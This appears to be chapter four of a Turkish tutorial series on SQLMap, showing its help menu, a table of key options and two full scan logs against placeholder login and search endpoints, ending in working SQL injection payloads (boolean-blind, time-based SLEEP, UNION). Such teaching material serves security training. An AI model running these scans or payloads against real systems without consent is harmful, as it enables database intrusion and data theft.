---
title: "Bölüm 4 - SQLMap Temel Kullanımı"
ana-not: "[[00_SQLMap_İndeks]]"
tarih: 2026-12-19
aliases:
  - SQLMap Temel Kullanımı
tags:
  - siber-guvenlik
  - web
  - sql-injection
  - sqlmap
---

# Bölüm 4 - SQLMap Temel Kullanımı

> 📚 [İndeks](00_SQLMap_%C4%B0ndeks.md)

SQLMap, web uygulamalarındaki SQL enjeksiyon zafiyetlerini tespit etmek ve sömürmek için güçlü bir araçtır.

## Yardım Menüsü
SQLMap, temel bilgileri içeren yardım menüsünü açmak için -h parametresini, gelişmiş yardım menüsü içinse -hh parametresini sunar.

```text
root@workstation:~# sqlmap -h
        ___
       __H__
 ___ ___[(]_____ ___ ___  {1.8.2#stable}
|_ -| . [']     | .'| . |
|___|_  ["]_|_|_|__,|  _|
      |_|V...       |_|   https://sqlmap.org

Usage: python3 sqlmap [options]

Options:
  -h, --help            Show basic help message and exit
  -hh                   Show advanced help message and exit
  --version             Show program's version number and exit
  -v VERBOSE            Verbosity level: 0-6 (default 1)

  Target:
    At least one of these options has to be provided to define the
    target(s)

    -u URL, --url=URL   Target URL (e.g. "http://www.site.com/vuln.php?id=1")
    -g GOOGLEDORK       Process Google dork results as target URLs

  Request:
    These options can be used to specify how to connect to the target URL

    --data=DATA         Data string to be sent through POST (e.g. "id=1")
    --cookie=COOKIE     HTTP Cookie header value (e.g. "PHPSESSID=a8d127e..")
    --random-agent      Use randomly selected HTTP User-Agent header value
    --proxy=PROXY       Use a proxy to connect to the target URL
    --tor               Use Tor anonymity network
    --check-tor         Check to see if Tor is used properly

  Injection:
    These options can be used to specify which parameters to test for,
    provide custom injection payloads and optional tampering scripts

    -p TESTPARAMETER    Testable parameter(s)
    --dbms=DBMS         Force back-end DBMS to provided value

  Detection:
    These options can be used to customize the detection phase

    --level=LEVEL       Level of tests to perform (1-5, default 1)
    --risk=RISK         Risk of tests to perform (1-3, default 1)

  Techniques:
    These options can be used to tweak testing of specific SQL injection
    techniques

    --technique=TECH..  SQL injection techniques to use (default "BEUSTQ")

  Enumeration:
    These options can be used to enumerate the back-end database
    management system information, structure and data contained in the
    tables

    -a, --all           Retrieve everything
    -b, --banner        Retrieve DBMS banner
    --current-user      Retrieve DBMS current user
    --current-db        Retrieve DBMS current database
    --passwords         Enumerate DBMS users password hashes
    --dbs               Enumerate DBMS databases
    --tables            Enumerate DBMS database tables
    --columns           Enumerate DBMS database table columns
    --schema            Enumerate DBMS schema
    --dump              Dump DBMS database table entries
    --dump-all          Dump all DBMS databases tables entries
    -D DB               DBMS database to enumerate
    -T TBL              DBMS database table(s) to enumerate
    -C COL              DBMS database table column(s) to enumerate

  Operating system access:
    These options can be used to access the back-end database management
    system underlying operating system

    --os-shell          Prompt for an interactive operating system shell
    --os-pwn            Prompt for an OOB shell, Meterpreter or VNC

  General:
    These options can be used to set some general working parameters

    --batch             Never ask for user input, use the default behavior
    --flush-session     Flush session files for current target

  Miscellaneous:
    These options do not fit into any other category

    --wizard            Simple wizard interface for beginner users

[!] to see full list of options run with '-hh'
```

## Temel SQLMap Parametreleri

| Parametre | Açıklama |
|---|---|
| `-h` | Temel yardım menüsü |
| `-hh` | Gelişmiş yardım menüsü |
| `-u/--url` | Hedef URL |
| `--data` | POST isteği olarak gönderilecek veri dizesi (örn. "id=1") |
| `-p` | SQL enjeksiyonunun test edileceği parametre |
| `--dbms` | Hedef veritabanı yönetim sistemini belirtir (örn. MySQL, Oracle) |
| `--level` | Testlerin kapsamı (1-5, varsayılan 1). Seviye arttıkça daha çok payload denenir; 2'de çerezler, 3'te User-Agent ve Referer başlıkları da test edilir |
| `--risk` | Payload'ların riski (1-3, varsayılan 1). 3, veriyi değiştirebilecek OR tabanlı payload'ları da dener; dikkatli kullanılmalıdır |
| `--technique` | Denenecek teknikler (varsayılan BEUSTQ, ayrıntısı "Yaygın Saldırı Teknikleri" bölümünde) |
| `--batch` | Soruları sormadan varsayılan cevaplarla ilerler |
| `--dump` | Tablo içeriğini çeker |
| `--os-shell` | Hedef sistemde komut yürütebilmek için bir kabuk açmayı dener |
| `--threads` | Eşzamanlı istek sayısı (varsayılan 1). Laboratuvarlarda artırmak gerekmez; time-based testlerde SQLMap bunu zaten kapatır |

## Hedef Belirleme ve İlk Tarama
SQLMap ile uygulama yapmak için UNION Based SQL Injection zafiyeti bulunan örnek bir web uygulaması kullanacağız.

Hedef belirtmek için -u parametresini kullanacağız. Uygulamanın adresini bu parametreye vererek tarama yapalım.

```text
root@workstation:~# sqlmap -u "http://example.com/?search=test"
        ___
       __H__
 ___ ___[']_____ ___ ___  {1.8.2#stable}
|_ -| . [)]     | .'| . |
|___|_  [)]_|_|_|__,|  _|
      |_|V...       |_|   https://sqlmap.org

[!] legal disclaimer: Usage of sqlmap for attacking targets without prior mutual consent is illegal. It is the end user's responsibility to obey all applicable local, state and federal laws. Developers assume no liability and are not responsible for any misuse or damage caused by this program

[*] starting @ 05:15:59 /2024-04-23/

[05:15:59] [INFO] testing connection to the target URL
[05:16:00] [INFO] checking if the target is protected by some kind of WAF/IPS
[05:16:00] [INFO] testing if the target URL content is stable
[05:16:00] [INFO] target URL content is stable
[05:16:00] [INFO] testing if GET parameter 'search' is dynamic
[05:16:00] [INFO] GET parameter 'search' appears to be dynamic
[05:16:00] [WARNING] heuristic (basic) test shows that GET parameter 'search' might not be injectable
[05:16:00] [INFO] testing for SQL injection on GET parameter 'search'
[05:16:00] [INFO] testing 'AND boolean-based blind - WHERE or HAVING clause'
[05:16:00] [INFO] GET parameter 'search' appears to be 'AND boolean-based blind - WHERE or HAVING clause' injectable (with --string="V50")
[05:16:01] [INFO] heuristic (extended) test shows that the back-end DBMS could be 'MySQL' 
it looks like the back-end DBMS is 'MySQL'. Do you want to skip test payloads specific for other DBMSes? [Y/n] Y
for the remaining tests, do you want to include all tests for 'MySQL' extending provided level (1) and risk (1) values? [Y/n] Y
[05:16:09] [INFO] testing 'MySQL >= 5.5 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (BIGINT UNSIGNED)'
[05:16:09] [INFO] testing 'MySQL >= 5.5 OR error-based - WHERE or HAVING clause (BIGINT UNSIGNED)'
[05:16:09] [INFO] testing 'MySQL >= 5.5 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (EXP)'
[05:16:09] [INFO] testing 'MySQL >= 5.5 OR error-based - WHERE or HAVING clause (EXP)'
[05:16:09] [INFO] testing 'MySQL >= 5.6 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (GTID_SUBSET)'
[05:16:09] [INFO] testing 'MySQL >= 5.6 OR error-based - WHERE or HAVING clause (GTID_SUBSET)'
[05:16:09] [INFO] testing 'MySQL >= 5.7.8 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (JSON_KEYS)'
[05:16:09] [INFO] testing 'MySQL >= 5.7.8 OR error-based - WHERE or HAVING clause (JSON_KEYS)'
[05:16:09] [INFO] testing 'MySQL >= 5.0 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (FLOOR)'
[05:16:09] [INFO] testing 'MySQL >= 5.0 OR error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (FLOOR)'
[05:16:09] [INFO] testing 'MySQL >= 5.1 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (EXTRACTVALUE)'
[05:16:09] [INFO] testing 'MySQL >= 5.1 OR error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (EXTRACTVALUE)'
[05:16:09] [INFO] testing 'MySQL >= 5.1 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (UPDATEXML)'
[05:16:09] [INFO] testing 'MySQL >= 5.1 OR error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (UPDATEXML)'
[05:16:09] [INFO] testing 'MySQL >= 4.1 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (FLOOR)'
[05:16:09] [INFO] testing 'MySQL >= 4.1 OR error-based - WHERE or HAVING clause (FLOOR)'
[05:16:09] [INFO] testing 'MySQL OR error-based - WHERE or HAVING clause (FLOOR)'
[05:16:10] [INFO] testing 'MySQL >= 5.1 error-based - PROCEDURE ANALYSE (EXTRACTVALUE)'
[05:16:10] [INFO] testing 'MySQL >= 5.5 error-based - Parameter replace (BIGINT UNSIGNED)'
[05:16:10] [INFO] testing 'MySQL >= 5.5 error-based - Parameter replace (EXP)'
[05:16:10] [INFO] testing 'MySQL >= 5.6 error-based - Parameter replace (GTID_SUBSET)'
[05:16:10] [INFO] testing 'MySQL >= 5.7.8 error-based - Parameter replace (JSON_KEYS)'
[05:16:10] [INFO] testing 'MySQL >= 5.0 error-based - Parameter replace (FLOOR)'
[05:16:10] [INFO] testing 'MySQL >= 5.1 error-based - Parameter replace (UPDATEXML)'
[05:16:10] [INFO] testing 'MySQL >= 5.1 error-based - Parameter replace (EXTRACTVALUE)'
[05:16:10] [INFO] testing 'Generic inline queries'
[05:16:10] [INFO] testing 'MySQL inline queries'
[05:16:10] [INFO] testing 'MySQL >= 5.0.12 stacked queries (comment)'
[05:16:10] [INFO] testing 'MySQL >= 5.0.12 stacked queries'
[05:16:10] [INFO] testing 'MySQL >= 5.0.12 stacked queries (query SLEEP - comment)'
[05:16:10] [INFO] testing 'MySQL >= 5.0.12 stacked queries (query SLEEP)'
[05:16:10] [INFO] testing 'MySQL < 5.0.12 stacked queries (BENCHMARK - comment)'
[05:16:10] [INFO] testing 'MySQL < 5.0.12 stacked queries (BENCHMARK)'
[05:16:10] [INFO] testing 'MySQL >= 5.0.12 AND time-based blind (query SLEEP)'
[05:16:20] [INFO] GET parameter 'search' appears to be 'MySQL >= 5.0.12 AND time-based blind (query SLEEP)' injectable 
[05:16:20] [INFO] testing 'Generic UNION query (NULL) - 1 to 20 columns'
[05:16:20] [INFO] automatically extending ranges for UNION query injection technique tests as there is at least one other (potential) technique found
[05:16:20] [INFO] 'ORDER BY' technique appears to be usable. This should reduce the time needed to find the right number of query columns. Automatically extending the range for current UNION query injection technique test
[05:16:20] [INFO] target URL appears to have 4 columns in query
[05:16:20] [INFO] GET parameter 'search' is 'Generic UNION query (NULL) - 1 to 20 columns' injectable
GET parameter 'search' is vulnerable. Do you want to keep testing the others (if any)? [y/N] y
sqlmap identified the following injection point(s) with a total of 66 HTTP(s) requests:
---
Parameter: search (GET)
    Type: boolean-based blind
    Title: AND boolean-based blind - WHERE or HAVING clause
    Payload: search=test' AND 6947=6947 AND 'VbfP'='VbfP

    Type: time-based blind
    Title: MySQL >= 5.0.12 AND time-based blind (query SLEEP)
    Payload: search=test' AND (SELECT 7336 FROM (SELECT(SLEEP(5)))hEtq) AND 'TDEc'='TDEc

    Type: UNION query
    Title: Generic UNION query (NULL) - 4 columns
    Payload: search=test' UNION ALL SELECT CONCAT(0x7162707a71,0x7359524f465474454f4a41484b7a4c72465472415161464d6d6b687179754f48624d764941576263,0x7176627a71),NULL,NULL,NULL-- -
---
[05:16:25] [INFO] the back-end DBMS is MySQL
web application technology: Nginx
back-end DBMS: MySQL >= 5.0.12
[05:16:26] [WARNING] HTTP error codes detected during run:
500 (Internal Server Error) - 52 times
[05:16:26] [INFO] fetched data logged to text files under '/root/.local/share/sqlmap/output/example.com'

[*] ending @ 05:16:26 /2024-04-23/
```
Yaptığımız en temel tarama sonucunda SQLMap, hedef sistemde kullanılan search GET parametresinde SQL Injection zafiyeti keşfetti. Bununla birlikte hedef sistemde kullanılan Veri Tabanı Yönetim Sistemi (DBMS) olarak MySQL kullanıldığını, web sunucu olarak Nginx kullanıldığını tespit ettik.

SQLMap ayrıca istersek manuel olarak da kullanabilmemiz için 3 tür (Boolean-based Blind, Time-based Blind, UNION query) SQL Injection payloadını bizlere sundu.

## Post Verisi Üzerinden SQL Injection Saldırısı
SQLMap ile post verisi üzerinden SQL enjeksiyonu uygulaması yapmak için giriş formunda SQL Injection zafiyeti bulunan örnek bir web uygulaması kullanacağız.

Post verilerini belirtmek için --data parametresini kullanacağız ve test etmek istediğimiz alanı belirtmek için -p parametresini kullanacağız.

```text
root@workstation:~# sqlmap -u "http://example.com/login.php" --data="username=test&password=test" -p "username"
        ___
       __H__
 ___ ___[,]_____ ___ ___  {1.8.2#stable}
|_ -| . [.]     | .'| . |
|___|_  [)]_|_|_|__,|  _|
      |_|V...       |_|   https://sqlmap.org

[!] legal disclaimer: Usage of sqlmap for attacking targets without prior mutual consent is illegal. It is the end user's responsibility to obey all applicable local, state and federal laws. Developers assume no liability and are not responsible for any misuse or damage caused by this program

[*] starting @ 07:25:20 /2024-04-23/

[07:25:20] [INFO] testing connection to the target URL
you have not declared cookie(s), while server wants to set its own ('PHPSESSID=b0qise4d367...mb1fvv4l17'). Do you want to use those [Y/n] n
[07:25:22] [INFO] testing if the target URL content is stable
[07:25:22] [INFO] target URL content is stable
[07:25:22] [WARNING] heuristic (basic) test shows that POST parameter 'username' might not be injectable
[07:25:22] [INFO] testing for SQL injection on POST parameter 'username'
[07:25:22] [INFO] testing 'AND boolean-based blind - WHERE or HAVING clause'
[07:25:23] [INFO] testing 'Boolean-based blind - Parameter replace (original value)'
[07:25:23] [INFO] testing 'MySQL >= 5.1 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (EXTRACTVALUE)'
[07:25:24] [INFO] testing 'PostgreSQL AND error-based - WHERE or HAVING clause'
[07:25:24] [INFO] testing 'Microsoft SQL Server/Sybase AND error-based - WHERE or HAVING clause (IN)'
[07:25:24] [INFO] testing 'Oracle AND error-based - WHERE or HAVING clause (XMLType)'
[07:25:25] [INFO] testing 'Generic inline queries'
[07:25:25] [INFO] testing 'PostgreSQL > 8.1 stacked queries (comment)'
[07:25:25] [INFO] testing 'Microsoft SQL Server/Sybase stacked queries (comment)'
[07:25:25] [INFO] testing 'Oracle stacked queries (DBMS_PIPE.RECEIVE_MESSAGE - comment)'
[07:25:25] [INFO] testing 'MySQL >= 5.0.12 AND time-based blind (query SLEEP)'
[07:25:36] [INFO] POST parameter 'username' appears to be 'MySQL >= 5.0.12 AND time-based blind (query SLEEP)' injectable 
it looks like the back-end DBMS is 'MySQL'. Do you want to skip test payloads specific for other DBMSes? [Y/n] Y
for the remaining tests, do you want to include all tests for 'MySQL' extending provided level (1) and risk (1) values? [Y/n] Y
[07:25:40] [INFO] testing 'Generic UNION query (NULL) - 1 to 20 columns'
[07:25:40] [INFO] automatically extending ranges for UNION query injection technique tests as there is at least one other (potential) technique found
[07:25:40] [INFO] 'ORDER BY' technique appears to be usable. This should reduce the time needed to find the right number of query columns. Automatically extending the range for current UNION query injection technique test
[07:25:40] [INFO] target URL appears to have 11 columns in query
got a 302 redirect to 'http://example.com/index.php'. Do you want to follow? [Y/n] Y
redirect is a result of a POST request. Do you want to resend original POST data to a new location? [y/N] N
injection not exploitable with NULL values. Do you want to try with a random integer value for option '--union-char'? [Y/n] Y
[07:25:54] [WARNING] if UNION based SQL injection is not detected, please consider forcing the back-end DBMS (e.g. '--dbms=mysql') 
[07:25:56] [INFO] target URL appears to be UNION injectable with 11 columns
injection not exploitable with NULL values. Do you want to try with a random integer value for option '--union-char'? [Y/n] Y
[07:26:07] [INFO] checking if the injection point on POST parameter 'username' is a false positive
POST parameter 'username' is vulnerable. Do you want to keep testing the others (if any)? [y/N] N
sqlmap identified the following injection point(s) with a total of 260 HTTP(s) requests:
---
Parameter: username (POST)
    Type: time-based blind
    Title: MySQL >= 5.0.12 AND time-based blind (query SLEEP)
    Payload: username=test' AND (SELECT 8305 FROM (SELECT(SLEEP(5)))KJaT) AND 'FpEA'='FpEA&password=test
---
[07:26:25] [INFO] the back-end DBMS is MySQL
[07:26:25] [WARNING] it is very important to not stress the network connection during usage of time-based payloads to prevent potential disruptions 
web application technology: Nginx, PHP
back-end DBMS: MySQL >= 5.0.12
[07:26:25] [WARNING] HTTP error codes detected during run:
500 (Internal Server Error) - 49 times
[07:26:25] [INFO] fetched data logged to text files under '/root/.local/share/sqlmap/output/example.com'

[*] ending @ 07:26:25 /2024-04-23/
```
Yapmış olduğumuz bu tarama sonucunda username post verisinde bir SQL Injection zafiyeti tespit edildi.

---
> 📚 [İndeks](00_SQLMap_%C4%B0ndeks.md)
